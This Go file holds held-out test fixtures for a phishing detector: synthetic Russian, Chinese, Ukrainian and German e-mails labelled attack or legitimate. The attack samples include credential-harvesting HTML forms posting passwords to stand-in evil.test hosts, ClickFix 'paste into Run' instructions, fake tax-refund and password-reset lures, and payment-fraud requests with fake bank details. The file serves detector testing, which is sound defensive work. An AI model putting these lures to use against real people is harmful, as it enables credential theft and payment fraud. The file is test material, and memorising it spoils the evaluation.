package attacks

// heldOutSamples are written after the phrase packs were frozen (commit
// "heuristics: language detection and ..."), with other wordings and
// scenarios than the tuned set, and were not used to change the packs:
// their static results are the untuned numbers. Russian, Chinese, a little
// Ukrainian, and German as a language with no phrase pack, which only the
// LLM gate's language clause covers.
var heldOutSamples = []Sample{
	// --- Russian ---------------------------------------------------------------
	{ID: "ho-ru-a1-payslip-portal", Lang: "ru", HeldOut: true, Technique: "Payroll lure", Variant: "'your payslip changed, sign in to see it' with a link to an outside host",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "Бухгалтерия Corp", "payroll@corp-zarplata.evil.test"), alice, hdr("utf-8", "Изменения в расчётном листке за ноябрь"), nil, htmlIn("utf-8", `<html><body>
<p>Добрый день!</p>
<p>В ваш расчётный листок за ноябрь внесены изменения: перерасчёт премии и удержаний.</p>
<p>Ознакомиться с листком можно в личном кабинете сотрудника. Авторизуйтесь корпоративным логином и паролем:</p>
<p><a href="https://corp-zarplata.evil.test/lk/payslip">Открыть расчётный листок</a></p>
<p>Бухгалтерия</p></body></html>`))
		}},
	{ID: "ho-ru-a2-tax-refund", Lang: "ru", HeldOut: true, Technique: "Refund lure", Variant: "fictional tax service promises a refund, form on an outside host asks for card details",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "Налоговый сервис", "uvedomlenie@nalog-vozvrat.evil.test"), alice, hdr("utf-8", "Вам начислен налоговый вычет 12 480 руб."), nil, textIn("utf-8", `Уважаемый налогоплательщик!

По результатам проверки декларации вам начислен налоговый вычет
в размере 12 480 руб. Для зачисления средств заполните заявление
и укажите данные банковской карты до 15 декабря:

https://nalog-vozvrat.evil.test/zayavlenie

После указанной даты заявление аннулируется.

Налоговый сервис`))
		}},
	{ID: "ho-ru-a3-voicemail-html", Lang: "ru", HeldOut: true, Technique: "HTML attachment", Variant: "'new voice message' with an HTML attachment that asks for the mail password",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			page := `<!DOCTYPE html><html><head><meta charset="utf-8"><title>Голосовое сообщение</title></head><body>
<p>Для прослушивания войдите в почту.</p>
<form action="https://voice-msg.evil.test/collect" method="post"><input name="email"><input name="password" type="password"><button>Прослушать</button></form>
</body></html>`
			return message(named("utf-8", "Телефония", "voicemail@voice-msg.evil.test"), alice, hdr("utf-8", "Новое голосовое сообщение (0:47)"), nil, b.multipart("mixed",
				textIn("utf-8", "Вам оставлено голосовое сообщение длительностью 0:47 с номера +7 (555) 010-01-12.\nЗапись во вложении."),
				attach("Golosovoe_0047.html", "text/html", []byte(page))))
		}},
	{ID: "ho-ru-a4-ceo-payment", Lang: "ru", HeldOut: true, Technique: "Business e-mail compromise", Variant: "director asks for an urgent payment to a new supplier today, no link",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "Директор Corp", "director.corp@evil.test"), alice, hdr("utf-8", "Платёж сегодня"), nil, textIn("utf-8", `Алиса,

сегодня до 16:00 нужно оплатить аванс новому поставщику по договору
№ 77/26, 1 380 000 руб. Реквизиты ниже, в бухгалтерию пока не передавай,
я сам согласую с финансовым директором.

Получатель: ООО «Вектор»
Р/с 40702810000000000077
Банк: Пример-Банк

Мне не звони, я на переговорах. Как оплатишь, пришли платёжку.`))
		}},
	{ID: "ho-ru-a5-password-changed", Lang: "ru", HeldOut: true, Technique: "Account e-mail twin", Variant: "'your password was changed, if it was not you, cancel here' with a link to an outside host",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "Corp ID", "security@corp-id-alert.evil.test"), alice, hdr("utf-8", "Пароль вашей учётной записи изменён"), nil, htmlIn("utf-8", `<html><body>
<p>Здравствуйте!</p>
<p>Пароль учётной записи alice@corp.test был изменён сегодня в 03:12 с устройства Windows, Новосибирск.</p>
<p>Если это сделали вы, ничего делать не нужно. Если нет, срочно отмените изменение и защитите учётную запись:</p>
<p><a href="https://corp-id-alert.evil.test/revert">Отменить изменение</a></p>
<p>Corp ID</p></body></html>`))
		}},
	{ID: "ho-ru-a6-phone-2fa", Lang: "ru", HeldOut: true, Technique: "Account e-mail twin", Variant: "'new security policy, confirm your phone for two-step sign-in' with a link to an outside host",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "Отдел безопасности", "policy@corp-secure.evil.test"), alice, hdr("utf-8", "Новая политика безопасности: подтвердите номер телефона"), nil, textIn("utf-8", `Коллеги, добрый день!

С 10 декабря вход в корпоративные сервисы возможен только с двухэтапной
проверкой. Каждому сотруднику нужно привязать номер мобильного телефона
к своей учётной записи:

https://corp-secure.evil.test/2fa/phone

Пользователи без привязанного номера потеряют доступ к почте и VPN.

Отдел информационной безопасности`))
		}},
	{ID: "ho-ru-a7-clickfix-run", Lang: "ru", HeldOut: true, Technique: "ClickFix", Variant: "'the document does not display', open the Run window and paste, in an HTML body",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message(named("utf-8", "Документооборот", "edo@docflow-corp.evil.test"), alice, hdr("utf-8", "Документ на подпись: ошибка отображения"), nil, htmlIn("utf-8", `<html><body>
<p>Документ «Договор_поставки_2027.pdf» не удалось отобразить из-за ошибки шрифтов.</p>
<p>Чтобы исправить отображение:</p>
<ol><li>Нажмите клавиши Win и R, откроется окно «Выполнить».</li>
<li>Вставьте строку, которая уже скопирована в буфер обмена (Ctrl+V).</li>
<li>Нажмите Enter и обновите страницу.</li></ol>
<p>Служба электронного документооборота</p></body></html>`))
		}},
	{ID: "ho-ru-l1-it-maintenance", Lang: "ru", HeldOut: true, Technique: "Legitimate", Variant: "internal IT notice about Saturday maintenance, says no password change is needed (internal submission)",
		Legit: true, Min: "accept", Sender: "internal", build: func(b *builder) []byte {
			return message(named("utf-8", "Боб Лаб", "bob@corp.test"), alice, hdr("utf-8", "Плановые работы на почтовом сервере в субботу"), nil, textIn("utf-8", `Коллеги, добрый день!

В субботу, 12 декабря, с 10:00 до 14:00 на почтовом сервере пройдут
плановые работы. В это время почта может приходить с задержкой.

Менять пароль или входить куда-либо не нужно, никаких писем со ссылками
от ИТ по этому поводу не будет. Если такое письмо придёт, перешлите его
мне.

Боб, ИТ`))
		}},
	{ID: "ho-ru-l2-act-partner", Lang: "ru", HeldOut: true, Technique: "Legitimate", Variant: "partner sends the November reconciliation statement as a PDF, no password",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			pdf := pdfDoc{lines: []string{"Partner Ltd - reconciliation statement", "Period: November 2026", "Balance: RUB 0.00"}}.bytes()
			return message(named("utf-8", "Кэрол Партнер", "carol@partner.test"), alice, hdr("utf-8", "Акт сверки за ноябрь"), nil, b.multipart("mixed",
				textIn("utf-8", `Алиса, добрый день!

Направляю акт сверки взаиморасчётов за ноябрь. Расхождений нет, сальдо
нулевое. Подпишите, пожалуйста, и пришлите скан до конца недели.

Спасибо!
Кэрол`),
				attach("Akt_sverki_noyabr.pdf", "application/pdf", pdf)))
		}},
	{ID: "ho-ru-l3-partner-digest", Lang: "ru", HeldOut: true, Technique: "Legitimate", Variant: "partner's monthly digest with tracking links, one item on protecting your account",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message(named("utf-8", "Partner Ltd", "news@partner.test"), alice, hdr("utf-8", "Дайджест Partner Ltd: декабрь"), nil, htmlIn("utf-8", `<html><body>
<h2>Дайджест за декабрь</h2>
<p>Новый склад в Казани открыт, сроки поставок в Поволжье сократились до двух дней. <a href="`+track("https://www.partner.test/news/kazan")+`">Подробнее</a></p>
<p>Как защитить учётную запись в нашем портале: включите двухэтапную проверку в настройках профиля. <a href="`+track("https://www.partner.test/help/2fa")+`">Инструкция</a></p>
<p>График работы в праздники: с 31 декабря по 8 января. <a href="`+track("https://www.partner.test/news/holidays")+`">Читать</a></p>
<p>Вы получили это письмо как клиент Partner Ltd. <a href="`+track("https://www.partner.test/unsubscribe")+`">Отписаться</a></p>
</body></html>`))
		}},

	// --- Chinese ---------------------------------------------------------------
	{ID: "ho-zh-a1-tax-refund", Lang: "zh", HeldOut: true, Technique: "Refund lure", Variant: "fictional tax refund, form on an outside host asks for bank card details",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "电子税务通知", "notice@tax-refund-cn.evil.test"), alice, hdr("utf-8", "您有一笔个税退款待领取"), nil, textIn("utf-8", `尊敬的纳税人：

经核对，您2025年度个人所得税汇算可退税款为2,360.00元。
请于12月15日前登录退税页面填写银行卡信息，逾期未领取的退款将被取消：

https://tax-refund-cn.evil.test/tuishui

电子税务服务中心`))
		}},
	{ID: "ho-zh-a2-mailbox-upgrade", Lang: "zh", HeldOut: true, Technique: "Account e-mail twin", Variant: "'mailbox security upgrade, sign in within 24 hours' with a link to an outside host",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "邮件系统管理员", "admin@corp-mail-upgrade.evil.test"), alice, hdr("utf-8", "邮箱安全升级通知"), nil, htmlIn("utf-8", `<html><body>
<p>您好：</p>
<p>为提升企业邮箱安全性，系统将进行升级。请您在24小时内登录并完成账户验证，否则您的邮箱将无法正常收发邮件。</p>
<p><a href="https://corp-mail-upgrade.evil.test/verify">立即登录验证</a></p>
<p>信息技术部</p></body></html>`))
		}},
	{ID: "ho-zh-a3-boss-payment", Lang: "zh", HeldOut: true, Technique: "Business e-mail compromise", Variant: "general manager asks for a payment to a new supplier account today, no link",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "王总", "wang.gm.office@evil.test"), alice, hdr("utf-8", "今天务必付款"), nil, textIn("utf-8", `Alice：

我在外面开会，不方便接电话。今天下午四点前请把合同预付款
368,000元转到新供应商的账户，账户信息如下：

户名：星河贸易有限公司
账号：6222 0000 0000 0077
开户行：示例银行

此事暂时保密，付完把回单发我。`))
		}},
	{ID: "ho-zh-a4-voicemail-html", Lang: "zh", HeldOut: true, Technique: "HTML attachment", Variant: "'new voice message' with an HTML attachment that asks for the mail password",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			page := `<!DOCTYPE html><html><head><meta charset="utf-8"><title>语音留言</title></head><body>
<p>请登录邮箱后收听留言。</p>
<form action="https://voice-cn.evil.test/collect" method="post"><input name="email"><input name="password" type="password"><button>收听</button></form>
</body></html>`
			return message(named("utf-8", "语音信箱", "voicemail@voice-cn.evil.test"), alice, hdr("utf-8", "您有一条新的语音留言（0:52）"), nil, b.multipart("mixed",
				textIn("utf-8", "您有一条来自 +86 555 0100 0133 的语音留言，时长0:52。\n录音见附件。"),
				attach("yuyin_0052.html", "text/html", []byte(page))))
		}},
	{ID: "ho-zh-a5-clickfix-run", Lang: "zh", HeldOut: true, Technique: "ClickFix", Variant: "'fix the display error': press Win+R, paste, Enter, in an HTML body",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message(named("utf-8", "文档中心", "docs@doc-center-cn.evil.test"), alice, hdr("utf-8", "文件无法显示，请修复"), nil, htmlIn("utf-8", `<html><body>
<p>文件《2027年采购合同.pdf》因字体错误无法显示。</p>
<p>修复方法：</p>
<ol><li>同时按下 Windows 键和 R 键，打开"运行"对话框。</li>
<li>粘贴已复制的修复命令（Ctrl+V）。</li>
<li>按回车键，然后刷新页面。</li></ol>
<p>文档中心</p></body></html>`))
		}},
	{ID: "ho-zh-l1-meeting-notes", Lang: "zh", HeldOut: true, Technique: "Legitimate", Variant: "partner sends meeting notes as a PDF",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			pdf := pdfDoc{lines: []string{"Partner Ltd - meeting notes", "7 December 2026", "Q1 delivery plan agreed"}}.bytes()
			return message(named("utf-8", "Carol Partner", "carol@partner.test"), alice, hdr("utf-8", "会议纪要：第一季度交付计划"), nil, b.multipart("mixed",
				textIn("utf-8", `Alice，您好：

附件是今天会议的纪要，主要是第一季度的交付计划和验收时间。
如有需要修改的地方，请在周五前告诉我。

谢谢！
Carol`),
				attach("huiyi_jiyao.pdf", "application/pdf", pdf)))
		}},
	{ID: "ho-zh-l2-it-notice", Lang: "zh", HeldOut: true, Technique: "Legitimate", Variant: "internal IT maintenance notice, no link (internal submission)",
		Legit: true, Min: "accept", Sender: "internal", build: func(b *builder) []byte {
			return message(named("utf-8", "Bob Lab", "bob@corp.test"), alice, hdr("utf-8", "系统维护通知"), nil, textIn("utf-8", `各位同事：

本周六上午十点至下午两点，邮件服务器将进行例行维护，期间邮件可能延迟送达。
维护期间无需修改密码，也不会发送任何需要登录的链接。

信息技术部 Bob`))
		}},
	{ID: "ho-zh-l3-partner-newsletter", Lang: "zh", HeldOut: true, Technique: "Legitimate", Variant: "partner's product newsletter with tracking links",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message(named("utf-8", "Partner Ltd", "news@partner.test"), alice, hdr("utf-8", "Partner Ltd 十二月产品动态"), nil, htmlIn("utf-8", `<html><body>
<h2>十二月产品动态</h2>
<p>新版客户门户上线，订单查询更方便。<a href="`+track("https://www.partner.test/portal")+`">了解详情</a></p>
<p>节假日发货安排：12月31日至1月3日暂停发货。<a href="`+track("https://www.partner.test/holidays")+`">查看安排</a></p>
<p>如不想再收到此类邮件，请<a href="`+track("https://www.partner.test/unsubscribe")+`">退订</a>。</p>
</body></html>`))
		}},

	// --- Ukrainian (thin pack) -------------------------------------------------
	{ID: "ho-uk-a1-account-blocked", Lang: "uk", HeldOut: true, Technique: "Account suspension", Variant: "'your account will be blocked within 24 hours, confirm your data' with a link to an outside host",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "Служба підтримки пошти", "support@corp-poshta.evil.test"), alice, hdr("utf-8", "Ваш обліковий запис буде заблоковано"), nil, textIn("utf-8", `Шановний користувачу!

Через підозрілу активність ваш обліковий запис буде заблоковано
протягом 24 годин. Щоб зберегти доступ до пошти, підтвердіть свої дані
за посиланням:

https://corp-poshta.evil.test/confirm

Служба підтримки`))
		}},
	{ID: "ho-uk-a2-new-details", Lang: "uk", HeldOut: true, Technique: "Business e-mail compromise", Variant: "supplier announces new bank details from an unrelated domain, no link",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message(named("utf-8", "Керол Партнер", "carol@partner-rakhunky.evil.test"), alice, hdr("utf-8", "Рахунок 2026-1219 та нові реквізити"), nil, textIn("utf-8", `Добрий день, Алісо!

Надсилаю рахунок 2026-1219 за грудень. Звертаю вашу увагу, що ми змінили
банківські реквізити, старий рахунок закрито. Будь ласка, оплатіть
сьогодні на новий рахунок:

IBAN: DE00 0000 0000 0000 0000 98
Банк: Example Bank AG

З повагою,
Керол`))
		}},

	// --- German (no phrase pack) -------------------------------------------------
	{ID: "ho-de-a1-password-expiry", Lang: "de", HeldOut: true, Technique: "Account e-mail twin", Variant: "'your password expires today, confirm your account' with a link to an outside host",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message("Corp IT-Service <it-service@corp-konto.evil.test>", alice, hdr("utf-8", "Ihr Passwort läuft heute ab"), nil, textIn("utf-8", `Sehr geehrte Mitarbeiterin, sehr geehrter Mitarbeiter,

das Passwort für Ihr Konto bei der Corp läuft heute ab. Damit Sie weiterhin
auf Ihre E-Mails zugreifen können, bestätigen Sie bitte Ihr Konto über den
folgenden Link und behalten Sie Ihr aktuelles Passwort bei:

https://corp-konto.evil.test/bestaetigen

Ohne Bestätigung wird der Zugang noch heute gesperrt.

Mit freundlichen Grüßen
Ihr IT-Service`))
		}},
	{ID: "ho-de-a2-invoice-html", Lang: "de", HeldOut: true, Technique: "HTML attachment", Variant: "'invoice attached' with an HTML attachment that asks for the mail password",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			page := `<!DOCTYPE html><html><head><meta charset="utf-8"><title>Rechnung</title></head><body>
<p>Bitte melden Sie sich an, um die Rechnung anzuzeigen.</p>
<form action="https://rechnung-online.evil.test/collect" method="post"><input name="email"><input name="password" type="password"><button>Anzeigen</button></form>
</body></html>`
			return message("Buchhaltung <rechnung@rechnung-online.evil.test>", alice, hdr("utf-8", "Rechnung Nr. 2026-4471"), nil, b.multipart("mixed",
				textIn("utf-8", "Guten Tag,\n\nanbei erhalten Sie die Rechnung Nr. 2026-4471 für den Monat November. Bitte prüfen Sie die Rechnung und überweisen Sie den Betrag innerhalb der nächsten Tage.\n\nMit freundlichen Grüßen\nIhre Buchhaltung"),
				attach("Rechnung_2026-4471.html", "text/html", []byte(page))))
		}},
	{ID: "ho-de-l1-partner-update", Lang: "de", HeldOut: true, Technique: "Legitimate", Variant: "partner's German project update with a link to the partner's own site",
		Legit: true, Min: "accept", Sender: "partner", build: func(b *builder) []byte {
			return message("Carol Partner <carol@partner.test>", alice, "Projektstand Dezember", nil, textIn("utf-8", `Hallo Alice,

der aktuelle Projektstand ist jetzt auf unserer Projektseite. Die Lieferung
für das erste Quartal ist bestätigt, und die Abnahme planen wir für die
zweite Januarwoche. Wenn Sie Fragen haben, melden Sie sich gern bei mir.

https://www.partner.test/projekte/q1

Viele Grüße
Carol`))
		}},
}
